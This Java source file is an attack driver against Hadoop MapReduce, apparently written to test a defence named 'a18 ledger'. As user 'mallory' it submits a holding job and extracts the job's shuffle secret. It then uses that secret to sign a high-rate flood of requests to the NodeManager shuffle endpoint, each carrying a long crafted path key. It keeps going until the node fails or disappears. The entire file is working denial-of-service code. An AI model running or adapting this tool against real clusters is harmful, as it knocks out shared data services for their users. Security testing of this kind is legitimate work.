// A18 open-loop copy of the H-B8 attacker IxFlood.java (case file §2.5; original sha256 4720bf4b76cb64c2...).
// Changes (DESIGN 5.0 "Open-loop attackers", R-M8): the fetch loop is paced at --rate keys/s from one start time
// (request i is due at t0 + i/rate) and keeps issuing whatever the answers are (no --after-oom stop unless given);
// per second it logs offered (due), issued, admitted (HTTP 200), refused by the ledger (HTTP 500 whose body names
// "a18 ledger", any case), other errors and the largest lateness; TOTAL adds fullyIssued (every due request issued <= 1 s late).
// It still stops when no connection succeeds for 30 s (NodeManager gone).
// B8 attacker / driver (case file §2.5). Runs as HADOOP_USER_NAME=mallory (job submitter, simple auth).
//   submit  --state <file> [--hold-job 7200]   : submit the 1-map 1-reduce hold job; wait for map SUCCEEDED and
//                                                the reducer in its reduce phase; write state (job, attempt A, host,
//                                                port, shuffle secret) and exit (the job keeps running in YARN).
//   fetch   --state <file> --mode variant|same|suffix --len L --keys N [--start i0] [--threads 32]
//           [--after-oom 2000] [--suffix S] [--log <file>]
//                                              : signed keep-alive fetches; per-second log; totals at the end.
// Keys (variant): A + "/" + T(b19)..T(b0) + "./" x m, T(0)="//", T(1)="./", padded to exactly L characters.
import java.io.*;
import java.net.*;
import java.nio.charset.StandardCharsets;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;
import javax.crypto.SecretKey;
import org.apache.hadoop.conf.Configuration;
import org.apache.hadoop.fs.*;
import org.apache.hadoop.io.*;
import org.apache.hadoop.mapreduce.*;
import org.apache.hadoop.mapreduce.lib.output.NullOutputFormat;
import org.apache.hadoop.mapreduce.security.SecureShuffleUtils;
import org.apache.hadoop.mapreduce.security.TokenCache;
import org.apache.hadoop.mapreduce.security.token.JobTokenSecretManager;

public class IxFloodOL {
  // ---------------- the job ----------------
  public static class OneSplit extends InputSplit implements Writable {
    public long getLength() { return 0; }
    public String[] getLocations() { return new String[0]; }
    public void write(DataOutput out) {}
    public void readFields(DataInput in) {}
  }
  public static class OneInput extends InputFormat<NullWritable, NullWritable> {
    public List<InputSplit> getSplits(JobContext c) { return Collections.singletonList((InputSplit) new OneSplit()); }
    public RecordReader<NullWritable, NullWritable> createRecordReader(InputSplit s, TaskAttemptContext c) {
      return new RecordReader<NullWritable, NullWritable>() {
        public void initialize(InputSplit s, TaskAttemptContext c) {}
        public boolean nextKeyValue() { return false; }   // no records: the map emits nothing
        public NullWritable getCurrentKey() { return NullWritable.get(); }
        public NullWritable getCurrentValue() { return NullWritable.get(); }
        public float getProgress() { return 1f; }
        public void close() {}
      };
    }
  }
  public static class HoldReducer extends Reducer<Text, Text, NullWritable, NullWritable> {
    @Override public void run(Context ctx) throws IOException, InterruptedException {
      setup(ctx);
      Configuration conf = ctx.getConfiguration();
      Path stop = new Path(conf.get("b8.stop"));
      long until = System.currentTimeMillis() + 1000L * conf.getInt("b8.hold", 7200);
      FileSystem fs = stop.getFileSystem(conf);
      while (System.currentTimeMillis() < until && !fs.exists(stop)) {
        ctx.setStatus("B8 holding");
        ctx.progress();
        Thread.sleep(10000);
      }
      cleanup(ctx);
    }
  }

  static Map<String, String> args(String[] a) {
    Map<String, String> m = new HashMap<>();
    for (int i = 1; i < a.length; i++) {
      if (a[i].startsWith("--")) m.put(a[i].substring(2), i + 1 < a.length && !a[i + 1].startsWith("--") ? a[++i] : "true");
    }
    return m;
  }
  static long now() { return System.currentTimeMillis(); }
  static void say(String s) { System.out.println(now() + " " + s); System.out.flush(); }

  public static void main(String[] a) throws Exception {
    Map<String, String> o = args(a);
    if (a[0].equals("submit")) submit(o); else if (a[0].equals("fetch")) fetch(o); else throw new IllegalArgumentException(a[0]);
  }

  static void submit(Map<String, String> o) throws Exception {
    Configuration conf = new Configuration();
    String user = System.getenv("HADOOP_USER_NAME");
    conf.set("b8.stop", "/user/" + user + "/b8/stop");
    conf.setInt("b8.hold", Integer.parseInt(o.getOrDefault("hold-job", "7200")));
    Job job = Job.getInstance(conf, "A18-B8-ixflood");
    job.setJarByClass(IxFloodOL.class);
    job.setInputFormatClass(OneInput.class);
    job.setMapperClass(Mapper.class);
    job.setMapOutputKeyClass(Text.class);
    job.setMapOutputValueClass(Text.class);
    job.setReducerClass(HoldReducer.class);
    job.setNumReduceTasks(1);
    job.setOutputFormatClass(NullOutputFormat.class);
    job.submit();
    String jobId = job.getJobID().toString();
    say("submitted job=" + jobId + " app=" + jobId.replace("job_", "application_"));
    byte[] secret = TokenCache.getShuffleSecretKey(job.getCredentials());
    String attempt = null, http = null;
    long t0 = now();
    while (attempt == null) {
      for (TaskCompletionEvent ev : job.getTaskCompletionEvents(0, 10)) {
        if (ev.getStatus() == TaskCompletionEvent.Status.SUCCEEDED && ev.isMapTask()) {
          attempt = ev.getTaskAttemptId().toString(); http = ev.getTaskTrackerHttp();
        }
      }
      if (job.isComplete()) throw new IllegalStateException("job ended early: " + job.getStatus().getState());
      if (now() - t0 > 600000) throw new IllegalStateException("no map completion in 600 s");
      Thread.sleep(1000);
    }
    say("map attempt=" + attempt + " http=" + http);
    // the reducer: RUNNING and past its shuffle (progress > 2/3 = reduce phase), at most 180 s
    t0 = now();
    while (now() - t0 < 180000) {
      TaskReport[] r = job.getTaskReports(TaskType.REDUCE);
      if (r.length == 1 && r[0].getCurrentStatus() == org.apache.hadoop.mapred.TIPStatus.RUNNING && r[0].getProgress() > 0.667f) {
        say("reducer running progress=" + r[0].getProgress() + " state='" + r[0].getState() + "'"); break;
      }
      Thread.sleep(1000);
    }
    URL u = new URL(http);
    try (PrintWriter w = new PrintWriter(o.get("state"))) {
      w.println("job=" + jobId);
      w.println("attempt=" + attempt);
      w.println("host=" + u.getHost());
      w.println("port=" + u.getPort());
      w.println("secret=" + Base64.getEncoder().encodeToString(secret));
    }
    say("state written " + o.get("state"));
  }

  // ---------------- the fetch loop ----------------
  static String key(String A, int L, long i, String mode) {
    StringBuilder sb = new StringBuilder(L + 4).append(A).append('/');
    for (int b = 19; b >= 0; b--) sb.append(((i >> b) & 1) == 0 ? "//" : "./");
    while (sb.length() + 2 <= L) sb.append("./");
    if (sb.length() != L) throw new IllegalArgumentException("L parity: " + L + " got " + sb.length());
    return sb.toString();
  }

  static final AtomicLong sent = new AtomicLong(), ok = new AtomicLong(), c400 = new AtomicLong(), c401 = new AtomicLong(),
      c500 = new AtomicLong(), cOther = new AtomicLong(), connErr = new AtomicLong(), next = new AtomicLong(),
      refusedA18 = new AtomicLong(), late = new AtomicLong(), lateMaxMs = new AtomicLong();
  static volatile long t0Nanos;
  static volatile double rateKps;
  static final AtomicLong firstFailAt = new AtomicLong(-1), lastConnectOk = new AtomicLong(now());
  static final ConcurrentLinkedQueue<Long> lat = new ConcurrentLinkedQueue<>();
  static final ConcurrentHashMap<String, String> errBodies = new ConcurrentHashMap<>();
  static volatile boolean stop = false;
  static volatile long kAtFirstFail = -1;

  static void fetch(Map<String, String> o) throws Exception {
    Properties st = new Properties();
    try (FileReader r = new FileReader(o.get("state"))) { st.load(r); }
    final String job = st.getProperty("job"), A = st.getProperty("attempt"), host = st.getProperty("host");
    final int port = Integer.parseInt(st.getProperty("port"));
    final SecretKey sk = JobTokenSecretManager.createSecretKey(Base64.getDecoder().decode(st.getProperty("secret")));
    final String mode = o.getOrDefault("mode", "variant");
    final int L = Integer.parseInt(o.getOrDefault("len", "4000"));
    final long N = Long.parseLong(o.getOrDefault("keys", "1"));
    final long i0 = Long.parseLong(o.getOrDefault("start", "0"));
    final int T = Integer.parseInt(o.getOrDefault("threads", "32"));
    final long afterOom = Long.parseLong(o.getOrDefault("after-oom", "-1"));   // open loop: no stop by default
    rateKps = Double.parseDouble(o.getOrDefault("rate", "8000"));
    final String suffix = o.getOrDefault("suffix", "");
    say("fetch job=" + job + " A=" + A + " host=" + host + ":" + port + " mode=" + mode + " L=" + L + " N=" + N + " i0=" + i0 + " T=" + T
        + " rate=" + rateKps + " afterOom=" + afterOom);
    t0Nanos = System.nanoTime();
    if (mode.equals("variant") || mode.equals("same")) {
      String k0 = key(A, L, i0, mode);
      say("example key len=" + k0.length() + " line=" + ("GET /mapOutput?job=" + job + "&reduce=0&map=" + k0 + "&keepAlive=true HTTP/1.1").length()
          + " key0[0..120]=" + k0.substring(0, Math.min(120, k0.length())));
    }
    Thread rep = new Thread(() -> {
      long prevSent = 0;
      while (!stop) {
        try { Thread.sleep(1000); } catch (InterruptedException e) { return; }
        List<Long> l = new ArrayList<>(); Long x; while ((x = lat.poll()) != null) l.add(x);
        Collections.sort(l);
        long p50 = l.isEmpty() ? -1 : l.get(l.size() / 2), p99 = l.isEmpty() ? -1 : l.get(Math.min(l.size() - 1, (int) (l.size() * 0.99)));
        long s = sent.get();
        long due = Math.min(N, (long) ((System.nanoTime() - t0Nanos) / 1e9 * rateKps));
        System.out.println("S " + now() + " offered=" + due + " sent=" + s + " rps=" + (s - prevSent) + " k=" + ok.get() + " refusedA18=" + refusedA18.get()
            + " c400=" + c400.get() + " c401=" + c401.get()
            + " c500=" + c500.get() + " other=" + cOther.get() + " connErr=" + connErr.get() + " late=" + late.get() + " lateMaxMs=" + lateMaxMs.get()
            + " p50ms=" + p50 + " p99ms=" + p99);
        System.out.flush();
        prevSent = s;
      }
    });
    rep.setDaemon(true); rep.start();
    ExecutorService ex = Executors.newFixedThreadPool(T);
    for (int t = 0; t < T; t++) {
      ex.submit(() -> {
        Socket so = null; InputStream in = null; OutputStream out = null;
        byte[] buf = new byte[65536];
        while (!stop) {
          long i = next.getAndIncrement();
          if (i >= N) break;
          if (afterOom >= 0 && firstFailAt.get() >= 0 && sent.get() - firstFailAt.get() > afterOom) { stop = true; break; }
          // open loop: request i is due at t0 + i / rate
          long dueNs = t0Nanos + (long) (i * 1e9 / rateKps);
          long waitNs = dueNs - System.nanoTime();
          if (waitNs > 0) java.util.concurrent.locks.LockSupport.parkNanos(waitNs);
          else {
            long lateMs = -waitNs / 1000000;
            if (lateMs > 1000) late.incrementAndGet();
            long m; while (lateMs > (m = lateMaxMs.get()) && !lateMaxMs.compareAndSet(m, lateMs)) { }
          }
          if (now() - lastConnectOk.get() > 30000) { say("no successful connection for 30 s: stop"); stop = true; break; }
          String k = mode.equals("same") ? key(A, L, i0, mode) : mode.equals("suffix") ? A + suffix : key(A, L, i0 + i, mode);
          String uri = "/mapOutput?job=" + job + "&reduce=0&map=" + k + "&keepAlive=true";
          try {
            if (so == null) {
              so = new Socket(); so.connect(new InetSocketAddress(host, port), 5000); so.setSoTimeout(120000); so.setTcpNoDelay(true);
              in = new BufferedInputStream(so.getInputStream(), 65536); out = so.getOutputStream();
            }
            lastConnectOk.set(now());
            String hash = SecureShuffleUtils.hashFromString(SecureShuffleUtils.buildMsgFrom(new URL("http", "", port, uri)), sk);
            String req = "GET " + uri + " HTTP/1.1\r\nHost: " + host + ":" + port + "\r\nname: mapreduce\r\nversion: 1.0.0\r\nUrlHash: "
                + hash + "\r\n\r\n";
            long t1 = System.nanoTime();
            out.write(req.getBytes(StandardCharsets.US_ASCII)); out.flush();
            sent.incrementAndGet();
            String status = readLine(in);
            if (status == null) throw new EOFException("closed before status");
            long cl = -1; boolean close = false;
            String h;
            while ((h = readLine(in)) != null && !h.isEmpty()) {
              String hl = h.toLowerCase(Locale.ROOT);
              if (hl.startsWith("content-length:")) cl = Long.parseLong(h.substring(15).trim());
              if (hl.startsWith("connection:") && hl.contains("close")) close = true;
            }
            ByteArrayOutputStream body = new ByteArrayOutputStream();
            long left = cl < 0 ? 0 : cl;
            while (left > 0) { int n = in.read(buf, 0, (int) Math.min(buf.length, left)); if (n < 0) throw new EOFException("body"); body.write(buf, 0, Math.min(n, 4096 - Math.min(4096, body.size()))); left -= n; }
            lat.add((System.nanoTime() - t1) / 1000000);
            int code = Integer.parseInt(status.split(" ")[1]);
            if (code == 200) ok.incrementAndGet();
            else {
              String b = new String(body.toByteArray(), StandardCharsets.UTF_8);
              boolean a18 = code == 500 && b.toLowerCase(Locale.ROOT).contains("a18 ledger");
              if (code == 400) c400.incrementAndGet(); else if (code == 401) c401.incrementAndGet(); else if (a18) refusedA18.incrementAndGet(); else if (code == 500) c500.incrementAndGet(); else cOther.incrementAndGet();
              if (code >= 500 && !a18 && firstFailAt.compareAndSet(-1, sent.get())) { kAtFirstFail = ok.get(); say("FIRST FAILURE code=" + code + " at sent=" + sent.get() + " k=" + kAtFirstFail); }
              String sig = code + " " + b.replaceAll("[0-9]{6,}", "#").substring(0, Math.min(120, b.length()));
              if (errBodies.putIfAbsent(sig, "") == null) say("ERRBODY i=" + (i0 + i) + " " + status + " :: " + b.substring(0, Math.min(300, b.length())));
            }
            if (close || code != 200) { so.close(); so = null; }
          } catch (IOException e) {
            connErr.incrementAndGet();
            if (firstFailAt.compareAndSet(-1, sent.get())) { kAtFirstFail = ok.get(); say("FIRST FAILURE conn " + e + " at sent=" + sent.get() + " k=" + kAtFirstFail); }
            String sig = "conn " + e.getClass().getSimpleName() + " " + String.valueOf(e.getMessage()).replaceAll("[0-9]+", "#");
            if (errBodies.putIfAbsent(sig, "") == null) say("CONNERR i=" + (i0 + i) + " " + e);
            try { if (so != null) so.close(); } catch (IOException e2) { }
            so = null;
            try { Thread.sleep(200); } catch (InterruptedException ie) { return null; }
          }
        }
        try { if (so != null) so.close(); } catch (IOException e) { }
        return null;
      });
    }
    ex.shutdown();
    ex.awaitTermination(7, TimeUnit.DAYS);
    stop = true;
    say("TOTAL sent=" + sent.get() + " k=" + ok.get() + " refusedA18=" + refusedA18.get() + " c400=" + c400.get() + " c401=" + c401.get() + " c500=" + c500.get() + " other="
        + cOther.get() + " connErr=" + connErr.get() + " kAtFirstFail=" + kAtFirstFail + " nextIndex=" + (i0 + Math.min(next.get(), N))
        + " late=" + late.get() + " lateMaxMs=" + lateMaxMs.get() + " fullyIssued=" + (sent.get() >= N && late.get() == 0)
        + " seconds=" + String.format("%.1f", (System.nanoTime() - t0Nanos) / 1e9));
  }

  static String readLine(InputStream in) throws IOException {
    StringBuilder sb = new StringBuilder();
    int c;
    while ((c = in.read()) >= 0) {
      if (c == '\n') { int n = sb.length(); if (n > 0 && sb.charAt(n - 1) == '\r') sb.setLength(n - 1); return sb.toString(); }
      sb.append((char) c);
    }
    return sb.length() == 0 ? null : sb.toString();
  }
}
